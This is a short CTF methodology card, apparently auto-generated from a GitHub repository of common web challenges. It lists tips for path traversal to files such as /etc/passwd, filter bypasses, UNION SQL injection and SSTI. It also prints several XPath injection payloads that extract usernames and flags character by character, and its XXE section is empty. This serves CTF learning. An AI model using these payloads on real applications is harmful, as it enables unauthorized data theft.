# Web

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9EACFF8FA9CF4CD`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: web/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Test simple LFI/path traversal first; many challenges hide flags in /etc/passwd or app roots. When filters block characters, try URL encoding or alternate protocol wrappers. For SQLi, start with UNION-based extraction; for SSTI, pivot to filter bypasses (attr, getitem).

## Concept

Test simple LFI/path traversal first; many challenges hide flags in /etc/passwd or app roots. When filters block characters, try URL encoding or alternate protocol wrappers. For SQLi, start with UNION-based extraction; for SSTI, pivot to filter bypasses (attr, getitem).

## Objective

Reproduce the documented solution for Web and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- XPath injection
- ImageMagick file read (XXE)

## Tools

curl, python, file, git

## Phases

### exploitation: XPath injection

Perform the documented XPath injection step.

Documented artifact:
'or string-length(name(.))=5 or '!'='
' or substring(//user[userid=5]/username,2,1)=codepoints-to-string(INT) or '!'='
'or contains(.,'admin') or'
a' or (substring((//flag)[1],1,1))='a

### analysis: ImageMagick file read (XXE)

Perform the documented ImageMagick file read (XXE) step.

Documented artifact:

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `web/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
